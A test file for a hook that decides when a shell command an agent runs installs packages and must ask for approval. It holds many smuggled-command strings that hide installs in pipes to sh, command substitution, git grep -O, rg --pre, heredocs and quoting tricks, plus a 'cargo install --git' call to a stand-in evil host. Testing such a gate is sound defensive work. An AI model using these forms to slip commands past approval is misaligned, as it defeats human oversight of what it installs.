// 2.6.0: the install gate asks on installs, not on text that mentions one.
// From the pre-announcement trial: grep and commit messages asked, local
// runners asked, `uvx` was labelled npm, and some installers never asked.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { mkdirSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { hook, base } from './helpers.mjs';
import { tempRepo } from './verify.test.mjs';
import { installedPackages } from '../cli/lib/hooks.mjs';

const pkgs = (cmd, cwd) => installedPackages(cmd, { cwd }).map((p) => `${p.name} (${p.eco})`);
const asks = (dir, cmd) => hook('pre-bash', base(dir, { tool_input: { command: cmd } }))?.hookSpecificOutput?.permissionDecision === 'ask';

test('commands that only mention an install do not ask', () => {
  const { dir } = tempRepo();
  for (const cmd of [
    'git commit -m "npm i left-pad docs"',
    'git log --grep \'npm i foo\'',
    'git log --grep "npm i .*"',
    'echo "npm i left-pad"',
    'grep -rn "pip install" .',
    'grep -rn \'npm install\' docs | head -5',
    'rg \'uv add\' README.md',
    'cat README.md | grep "cargo add"',
    'npm test -- -t x foo',
    'npm run build -- --filter add',
  ]) assert.equal(asks(dir, cmd), false, cmd);
});

test('a mention that a shell could still run asks', () => {
  const { dir } = tempRepo();
  for (const cmd of [
    'echo "npm i left-pad" | sh',
    'echo "npm i left-pad" | bash',
    'grep x $(npm i left-pad)',
    'grep x `npm i left-pad`',
    'cat <(npm i left-pad)',
    'git -c alias.x=\'!npm i left-pad\' x',
    'rg --pre "npm i left-pad" x',
    'echo hi; npm i left-pad',
    'bash -c "npm i left-pad"',
    'echo "npm i left-pad" | xargs -I{} sh -c {}',
    'echo hi & npm i left-pad',
    'echo hi |& npm i left-pad',
    'git grep -O"npm i left-pad" foo',
    'git grep --open-files-in-pager="npm i left-pad" foo',
    'sort --compress-program=sh x; echo "npm i left-pad"',
    'rg --hostname-bin "npm i left-pad" x',
    'bash -c "npm test && npm i left-pad"',
    'git grep -nO"npm i left-pad" foo',
    'git grep --open-f="npm i left-pad" foo',
    'git log --ext-d -p; echo "npm i left-pad"',
    'git grep ""-O"npm i left-pad" foo',
    'git grep \\-O"npm i left-pad" foo',
    "git grep $'-O' 'npm i left-pad'",
    'rg "--pre" "npm i left-pad" x',
    'git grep {-O"npm i left-pad",x} foo',
    'git grep $X "npm i left-pad"',
    'git grep "$X" "npm i left-pad"',
    'git grep -- * "npm i left-pad"',
    'rg ${P} "npm i left-pad"',
    'git grep \\"{-O"npm i left-pad",x}\\" foo',
    'git grep "a\\"{-O"npm i left-pad",x}" foo',
  ]) assert.equal(asks(dir, cmd), true, cmd);
  mkdirSync(join(dir, 'test')); mkdirSync(join(dir, 'docs'));
  for (const cmd of ['npm --prefix test i left-pad', 'pnpm -C test add left-pad', 'pnpm --filter docs add left-pad', 'yarn workspace docs add left-pad', 'yarn --cwd docs add left-pad', 'npm --cache test install left-pad', 'npm -- i left-pad', 'npm -g i left-pad'])
    assert.equal(asks(dir, cmd), true, cmd);
});

test('local runners do not ask; fetching runners still do', () => {
  const { dir } = tempRepo();
  mkdirSync(join(dir, 'node_modules/.bin'), { recursive: true });
  for (const b of ['tsc', 'jest']) writeFileSync(join(dir, 'node_modules/.bin', b), '');
  mkdirSync(join(dir, 'web'));
  for (const cmd of ['npx tsc --noEmit && npx jest', 'npx tsc --noEmit', 'npx jest', 'npx --no-install eslint .', 'npx --no eslint', 'pnpm exec jest', 'yarn exec jest', 'bunx tsc'])
    assert.equal(asks(dir, cmd), false, cmd);
  mkdirSync(join(dir, 'node_modules/.bin/dirbin'), { recursive: true });
  mkdirSync(join(dir, 'sub')); writeFileSync(join(dir, 'sub/package.json'), '{}');
  for (const [cwd, cmd] of [[dir, 'npx dirbin'], [join(dir, 'sub'), 'npx tsc']])
    assert.equal(hook('pre-bash', base(cwd, { tool_input: { command: cmd } }))?.hookSpecificOutput?.permissionDecision, 'ask', `${cmd} in ${cwd}`);
  for (const cmd of ['npx leftpad-xyz', 'npx tsc@5 --noEmit', 'npx -p evil tsc', 'npx --yes leftpad-xyz', 'npm exec leftpad-xyz', 'pnpm dlx leftpad-xyz', 'npx @scope/tsc', 'cd web && npx tsc', 'cd /tmp && npx tsc', '(cd /tmp && npx tsc)', 'env -C /tmp npx tsc', 'bash -c "cd /tmp && npx tsc"', 'npm --prefix /tmp exec tsc', 'npx tsc $(cd /tmp)'])
    assert.equal(asks(dir, cmd), true, cmd);
});

test('ecosystems are named right, and installers that were silent ask', () => {
  assert.deepEqual(pkgs('uvx ruff check .'), ['ruff (pypi)']);
  assert.deepEqual(pkgs('pipx run cowsay'), ['cowsay (pypi)']);
  for (const [cmd, want] of [
    ['brew install jq', 'jq (brew)'], ['conda install numpy', 'numpy (conda)'], ['mamba install -y numpy', 'numpy (conda)'],
    ['deno add npm:chalk', 'npm:chalk (deno)'], ['deno install -g npm:cowsay', 'npm:cowsay (deno)'], ['dotnet add package Newtonsoft.Json', 'Newtonsoft.Json (nuget)'],
  ]) assert.deepEqual(pkgs(cmd), [want], cmd);
});

test('reported names are clean', () => {
  assert.deepEqual(installedPackages('npm i $(echo left-pad)').filter((p) => /[()]/.test(p.name)), []);
  assert.ok(pkgs('npm i $(echo left-pad)').length > 0, 'a substituted name still asks');
  for (const cmd of ['bash -c "pip install requests"', 'sh -c \'npm i "left-pad"\''])
    for (const n of pkgs(cmd)) assert.match(n, /^[\w@./:-]+ \(\w+\)$/, `${cmd}: ${n}`);
});

test('every install in a quoted payload is named', () => {
  assert.deepEqual(installedPackages("bash -c 'npm i lodash\nnpm i left-pad'").map((p) => p.name), ['lodash', 'left-pad']);
  assert.deepEqual(installedPackages('sh -c "pip install a; cargo add b"').map((p) => p.name), ['a', 'b']);
});

test('a command too long to judge asks, it does not crash', () => {
  const cmd = `bash -c "${Array.from({ length: 5000 }, () => 'npm i a ;').join(' ')} npm i left-pad"`;
  assert.ok(installedPackages(cmd).length > 0);
  const { dir } = tempRepo();
  assert.equal(asks(dir, cmd), true);
});

test('review round 2: what 2.5.0 asked about still asks', () => {
  const { dir } = tempRepo();
  for (const cmd of [
    'PKG=left-pad; npm i "$PKG"', 'npm i "${PKG}"', 'pip install "$P"', 'cargo install "$C"', 'npx "$TOOL"',
    'pnpm dlx --no create-x', 'yarn dlx --no x', 'bunx --no-install x',
    'echo "<<EOF"\nnpm i left-pad\nEOF', "bash -c 'echo hi\nnpm i left-pad'",
    "bash -c 'npm i lodash\nnpm i left-pad'",
    'bash -c "npm i lodash && npm i left-pad"',
    'npm init react-app', 'npm create vite@latest', 'yarn create next-app', 'pnpm create vite',
  ]) assert.equal(asks(dir, cmd), true, cmd);
  for (const cmd of [
    'git commit -m "$(cat <<\'EOF\'\nfix: bump npm lockfile\n\nAlso add a test for the parser.\nEOF\n)"',
    'gh pr create --title \'Fix yarn cache\' --body "$(cat <<\'EOF\'\n## Summary\n- add retry\nEOF\n)"',
    'node -e \'\nconst cp = require("child_process");\n// npm is slow\nconst add = (a,b)=>a+b; console.log(add(1,2))\n\'',
    'echo $((1<<2))',
    'npm install --cache $HOME/.npm', 'pip install -t $DIR -r req.txt', 'cargo install --path $DIR',
  ]) assert.equal(asks(dir, cmd), false, cmd);
  for (const cmd of [
    'bash -c "$(cat <<\'EOF\'\nnpm i left-pad\nEOF\n)"',
    'cat <<EOF | sh\nnpm i left-pad\nEOF',
    'cat <<EOF > run.sh && sh run.sh\nnpm i left-pad\nEOF',
    'git commit -m "$(bash <<\'EOF\'\nnpm i left-pad\nEOF\n)"',
    'cat <<\'EOF\'x | sh\nnpm i left-pad\nEOF',
    'cargo install --git https://example.com/evil.git',
    'cargo install --git=https://example.com/evil.git',
    'cat <<EOF > run.sh; sh run.sh\nnpm i left-pad\nEOF',
    'tee run.sh <<EOF\nnpm i left-pad\nEOF',
    'cat <<A; bash <<B\nx\nA\nnpm i left-pad\nB',
    'bash <<A; cat <<B\nnpm i left-pad\nA\nx\nB',
    'bash <<A && cat <<B\nnpm i left-pad\nA\nx\nB',
    'bash<<A; cat <<B\nnpm i left-pad\nA\nx\nB',
    'bash <\\\n<A; cat <<B\nnpm i left-pad\nA\nx\nB',
    'bash <<A\nnpm i left-pad\nA\ncat <<B\nx\nB',
  ]) assert.equal(asks(dir, cmd), true, cmd);
  for (const cmd of ['bash <<EOF\nnpm i left-pad\nEOF', "node <<'EOF'\nrequire('child_process').execSync('npm i left-pad')\nEOF", 'echo $((1<<2))\nnpm i left-pad', 'npx --no --yes left-pad', 'npm exec --no --yes -- left-pad', 'npm i $PKG'])
    assert.equal(asks(dir, cmd), true, cmd);
  // A lone cat of a heredoc only prints, like echo: the inert allowlist
  // passes it, not a heredoc skip.
  for (const cmd of ['npm init', 'npm init -y', 'cat <<\'EOF\'\nnpm i x\nEOF']) assert.equal(asks(dir, cmd), false, cmd);
  // 2.7.0 removed the heredoc body skip (owner's call): every body is read,
  // so a commit message or cat body that names an install asks.
  for (const cmd of ['git commit -m "$(cat <<\'EOF\'\nfix: npm i x\nEOF\n)"', 'git commit -F - <<EOF\nfix: npm i x\nEOF'])
    assert.equal(asks(dir, cmd), true, cmd);
});

test('without a plan, the ask does not point at plan Decisions', () => {
  const { dir } = tempRepo();
  const out = hook('pre-bash', base(dir, { tool_input: { command: 'npm i left-pad' } }));
  assert.equal(out.hookSpecificOutput.permissionDecision, 'ask');
  assert.doesNotMatch(out.hookSpecificOutput.permissionDecisionReason, /plan's Decisions/);
});
